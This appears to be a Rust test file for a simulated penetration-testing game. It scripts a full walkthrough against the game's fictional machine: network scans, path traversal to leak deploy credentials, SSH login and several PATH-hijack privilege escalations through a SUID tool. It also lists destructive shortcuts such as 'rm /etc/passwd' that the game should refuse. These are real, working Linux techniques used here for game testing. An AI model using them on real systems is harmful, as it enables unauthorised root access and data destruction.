//! Plays the first machine through typed commands only.

use engine::{Access, Alert, Game, LineKind, Outcome, Section, Seed, Turn};

fn text(turn: &Turn) -> String {
    turn.lines
        .iter()
        .map(|line| line.text.as_str())
        .collect::<Vec<_>>()
        .join("\n")
}

/// The part of `text` between two marks.
fn between<'a>(text: &'a str, start: &str, end: &str) -> &'a str {
    let position = text.find(start);
    let from = position.unwrap_or_else(|| panic!("{start:?} not in {text:?}")) + start.len();
    let length = text[from..].find(end).expect("end mark");
    &text[from..from + length]
}

/// Reads everything from the screen, as a player would, up to a user shell.
fn log_in(game: &mut Game) {
    let briefing: Vec<String> = game.briefing().into_iter().map(|l| l.text).collect();
    let briefing = briefing.join("\n");
    let range = between(&briefing, "sit in ", "\n").trim_end_matches('.');
    let sweep = text(&game.submit(&format!("nmap {range}")));
    let ip = sweep
        .lines()
        .find(|line| !line.contains("this machine"))
        .unwrap_or_default()
        .split_whitespace()
        .next()
        .expect("an address")
        .to_string();
    game.submit(&format!("nmap -T4 {ip}"));
    let index = text(&game.submit(&format!("curl http://{ip}/")));
    let link = between(&index, "href=\"", "opening-hours").to_string();
    let changes = text(&game.submit(&format!("curl \"http://{ip}{link}changes.txt\"")));
    let config = between(&changes, "moved to ", ",").to_string();
    let mut found = String::new();
    for depth in 1..=3 {
        let up = "../".repeat(depth);
        found = text(&game.submit(&format!("curl \"http://{ip}{link}{up}{config}\"")));
        if found.contains("DEPLOY_PASS") {
            break;
        }
    }
    let user = between(&found, "DEPLOY_USER=", "\n").to_string();
    let password = found.rsplit('=').next().expect("a password").to_string();
    game.submit(&format!("ssh {user}@{ip}"));
    assert!(game.prompt().secret);
    game.submit(&password);
    assert_eq!(game.nodes()[1].access, Access::User);
}

/// Finds the careless SUID tool: (its path, the command it calls).
fn careless_tool(game: &mut Game) -> (String, String) {
    let list = text(&game.submit("find / -perm -4000 2>/dev/null"));
    for path in list.lines().filter(|l| l.starts_with("/usr/local")) {
        let strings = text(&game.submit(&format!("strings {path}")));
        let command = strings
            .lines()
            .skip_while(|l| *l != "system")
            .nth(1)
            .expect("a command");
        if !command.starts_with('/') {
            let name = command.split(' ').next().expect("a name");
            return (path.to_string(), name.to_string());
        }
    }
    panic!("no careless tool");
}

#[test]
fn many_seeds_can_be_won() {
    for seed in 0..200 {
        let mut game = Game::new(Seed(seed));
        log_in(&mut game);
        let (tool, name) = careless_tool(&mut game);
        game.submit(&format!("echo /bin/sh > /tmp/{name}"));
        game.submit(&format!("chmod +x /tmp/{name}"));
        game.submit("export PATH=/tmp:$PATH");
        game.submit(&tool);
        assert_eq!(game.nodes()[1].access, Access::Root, "seed {seed}");
        game.submit("cat /root/flag.txt");
        assert_eq!(game.outcome(), Outcome::Won, "seed {seed}");
        assert!(game.detection() < 70.0, "seed {seed}: {}", game.detection());
        let report = game.report();
        assert_eq!(
            report
                .path
                .last()
                .and_then(|s| s.milestone.clone())
                .as_deref(),
            Some("Read the flag")
        );
        assert!(!report.mistakes.is_empty());
    }
}

/// Solutions that were not planned one by one.
#[test]
fn other_ways_to_root_also_work() {
    let ways: [&[&str]; 5] = [
        // Reuse an existing executable file, and set PATH for one command only.
        &[
            "cp /bin/sh /tmp/NAME; echo bash > /tmp/NAME",
            "PATH=/tmp:$PATH TOOL",
            "cat /root/flag.txt",
        ],
        // Read the flag from the script, without any shell.
        &[
            "cd /tmp",
            "echo cat /root/flag.txt > NAME; chmod 755 NAME",
            "PATH=.:$PATH TOOL",
        ],
        // Give the SUID bit to bash, then keep the rights with -p.
        &[
            "echo '#!/bin/sh' > /tmp/NAME",
            "echo 'chmod u+s /bin/bash' >> /tmp/NAME",
            "chmod +x /tmp/NAME && PATH=/tmp:$PATH TOOL",
            "bash -p",
            "cat /root/flag.txt",
        ],
        // Copy the flag somewhere readable.
        &[
            "echo 'cp /root/flag.txt /tmp/f; chmod 644 /tmp/f' > /tmp/NAME",
            "chmod a+x /tmp/NAME",
            "export PATH=/tmp:$PATH",
            "TOOL",
            "cat /tmp/f",
        ],
        // Open /root to everyone.
        &[
            "echo 'chmod 777 /root /root/flag.txt' > ~/NAME; chmod +x ~/NAME",
            "export PATH=~:$PATH; TOOL",
            "cd /root",
            "cat flag.txt",
        ],
    ];
    for way in ways {
        let mut game = Game::new(Seed(7));
        log_in(&mut game);
        let (tool, name) = careless_tool(&mut game);
        let mut screen = String::new();
        for line in way {
            let line = line.replace("NAME", &name).replace("TOOL", &tool);
            screen += &format!("$ {line}\n{}\n", text(&game.submit(&line)));
        }
        assert_eq!(game.outcome(), Outcome::Won, "{screen}");
    }
}

#[test]
fn shortcuts_that_should_fail_do_fail() {
    let mut game = Game::new(Seed(7));
    log_in(&mut game);
    for line in [
        "cat /root/flag.txt",
        "cat /etc/shadow",
        "sudo cat /root/flag.txt",
        "chmod 777 /root",
        "chmod u+s /bin/bash",
        "echo x > /usr/bin/tar",
        "rm /etc/passwd",
        "bash -p",
        "ls /root",
        "cd /root",
        "find /root",
    ] {
        game.submit(line);
        assert_eq!(game.outcome(), Outcome::Playing, "{line}");
        assert_eq!(game.nodes()[1].access, Access::User, "{line}");
    }
    // An unmodified PATH runs the real program: no root.
    let (tool, _) = careless_tool(&mut game);
    assert!(!game.submit(&tool).lines.is_empty());
    assert_eq!(game.nodes()[1].access, Access::User);
}

#[test]
fn the_same_seed_gives_the_same_run() {
    let mut a = Game::new(Seed(0xABCD_1234));
    let mut b = Game::new(Seed(0xABCD_1234));
    assert_eq!(a.briefing(), b.briefing());
    log_in(&mut a);
    log_in(&mut b);
    assert_eq!(a.journal(), b.journal());
    // Fixed values: they must never change, or old seeds would break.
    assert_eq!(a.company(), Game::new(Seed(0xABCD_1234)).company());
    assert_eq!(Seed::parse("abcd-1234"), Some(Seed(0xABCD_1234)));
    assert_eq!(Seed(0xABCD_1234).to_string(), "ABCD-1234");
    for bad in ["", "xyz", "+12", "123456789"] {
        assert_eq!(Seed::parse(bad), None);
    }
}

#[test]
fn both_resources_can_run_out() {
    let mut game = Game::new(Seed(1));
    for _ in 0..3 {
        game.submit("wait 60");
    }
    assert_eq!(game.outcome(), Outcome::OutOfTime);

    let mut game = Game::new(Seed(1));
    let mut seen = Vec::new();
    while game.outcome() == Outcome::Playing {
        game.submit("nmap -T4 10.0.0.1");
        if seen.last() != Some(&game.alert()) {
            seen.push(game.alert());
        }
    }
    assert_eq!(game.outcome(), Outcome::Detected);
    assert_eq!(seen, [Alert::Calm, Alert::Alert, Alert::Hunt]);
}

#[test]
fn hints_come_in_two_levels() {
    let mut game = Game::new(Seed(1));
    let first = game.submit("hint");
    let second = game.submit("hint");
    let third = game.submit("hint");
    assert_eq!((first.minutes, second.minutes, third.minutes), (5, 10, 0));
    assert_ne!(first.lines[0], second.lines[0]);
    assert_eq!(second.lines[0], third.lines[0]);
}

#[test]
fn completion_knows_commands_paths_and_hosts() {
    let mut game = Game::new(Seed(7));
    assert_eq!(game.complete("nm").line, "nmap ");
    assert_eq!(game.complete("cat re").line, "cat readme.txt ");
    assert_eq!(game.complete("cd /ho").line, "cd /home/");
    assert!(game.complete("c").options.contains(&"curl".to_string()));
    log_in(&mut game);
    let ip = game.nodes()[1].ip.clone().expect("known");
    assert_eq!(game.complete("ssh bob@1").line, format!("ssh bob@{ip} "));
    assert_eq!(game.complete("cat ~/n").line, "cat ~/notes.txt ");
}

#[test]
fn the_notebook_fills_itself() {
    let mut game = Game::new(Seed(7));
    assert!(game.journal().is_empty());
    log_in(&mut game);
    for section in [Section::Hosts, Section::Ports, Section::Credentials] {
        assert!(game.journal().iter().any(|e| e.section == section));
    }
}

/// Whatever is typed, the game answers. It never panics.
#[test]
fn strange_input_is_harmless() {
    let mut game = Game::new(Seed(3));
    log_in(&mut game);
    let lines = [
        "",
        "   ",
        ";",
        "&&",
        ">",
        "> /tmp/x",
        "echo > ",
        "echo \"",
        "é'",
        "$",
        "${",
        "${}",
        "~",
        "echo $NOPE ${HOME",
        "cd é/../..",
        "cd ../../../..",
        "ls -Z",
        "cat",
        "cat /",
        "strings",
        "find -perm",
        "find . -perm -",
        "find . -perm é",
        "find / -name",
        "chmod",
        "chmod +x",
        "chmod é /tmp",
        "cp",
        "cp a",
        "cp / /tmp",
        "nmap",
        "nmap /",
        "nmap a/24",
        "nmap -p",
        "curl",
        "curl ://",
        "curl http://é?%",
        "ssh",
        "ssh @",
        "ssh a@b",
        "su nobody",
        "id nobody",
        "export",
        "export =",
        "export A",
        "export PATH=",
        "ls",
        "export PATH=/usr/bin",
        "ip",
        "wait 0",
        "wait -1",
        "wait 99999999999",
        "help nothing",
        "which",
        "exit",
        "exit",
        "exit",
        "PATH= ls",
        "A=1",
        "sh -c",
        "sh -c 'sh -c id'",
        "sh -x",
        "echo a | cat",
    ];
    for line in lines {
        game.submit(line);
        let _ = game.complete(line);
    }
    // A script that calls itself stops.
    game.submit("cd /tmp; echo ./loop > loop; chmod +x loop");
    let turn = game.submit("./loop");
    assert!(turn.lines.iter().any(|l| l.kind == LineKind::Error));
}
